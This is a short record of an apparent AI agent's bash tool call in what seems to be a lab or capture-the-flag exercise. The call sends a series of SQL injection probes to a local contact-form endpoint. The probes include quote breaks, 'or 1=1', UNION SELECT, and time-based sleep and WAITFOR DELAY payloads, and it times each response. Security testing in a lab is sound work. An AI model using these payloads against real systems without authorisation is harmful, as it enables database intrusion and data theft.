# Action Call Record

## Action

- Name: directly_call_tool
- Human Readable Thought: 

## Params

```json
{"@action":"directly_call_tool","directly_call_tool_name":"bash","directly_call_tool_params":{"accepted-exit-codes":"0,1","command":"post(){ curl -s -o /tmp/r.txt -w '%{time_total}' -X POST http://127.0.0.1:32867/send.php --data-urlencode \"email=a@b.com\" --data-urlencode \"fullname=$1\" --data-urlencode \"phone=123\" --data-urlencode \"subject=t\"; echo \" | $1\"; grep -c 'Contact sent successfully' /tmp/r.txt; }\npost \"test'\npost \"test\\\"\"\npost \"test'--\"\npost \"test' and 1=1--\"\npost \"test' or 1=1--\"\npost \"test' sleep(3)--\"\npost \"test' UNION SELECT 1--\"\npost \"test'; WAITFOR DELAY '0:0:3'--\"\npost \"test\\\" or 1=1--\""},"identifier":"curl_error_based_tests"}
```

